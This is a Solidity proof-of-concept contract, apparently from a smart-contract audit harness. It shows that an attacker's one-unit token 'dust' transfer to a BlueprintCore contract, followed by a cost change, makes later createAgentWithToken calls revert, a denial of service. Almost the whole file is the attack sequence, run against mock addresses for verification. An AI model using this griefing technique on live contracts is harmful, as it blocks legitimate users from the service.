// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _data(bytes32 pid) private view returns (bytes memory) {
        return abi.encodeWithSelector(
            BlueprintCore.createAgentWithToken.selector,
            pid,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);

        _setup();

        // Probe before: legitimate agent creation must succeed
        bytes32 pid1 = keccak256("project-1");
        vm.prank(VICTIM);
        bool okBefore = _probe("createAgentWithToken", address(blueprint), _data(pid1));
        assertTrue(okBefore, "before probe failed");

        // Attack: dust donation to blueprint
        mockToken.mint(ATTACKER, 1);
        vm.prank(ATTACKER);
        mockToken.transfer(address(blueprint), 1);

        // Admin reconfigures cost while dust is present
        blueprint.setCreateAgentTokenCost(address(mockToken), 200e18);

        // Probe after: fresh legitimate agent creation must now revert if DoS claim holds
        bytes32 pid2 = keccak256("project-2");
        vm.prank(VICTIM);
        bool okAfter = _probe("createAgentWithToken", address(blueprint), _data(pid2));
        assertFalse(okAfter, "after probe should revert (DoS)");
    }
}
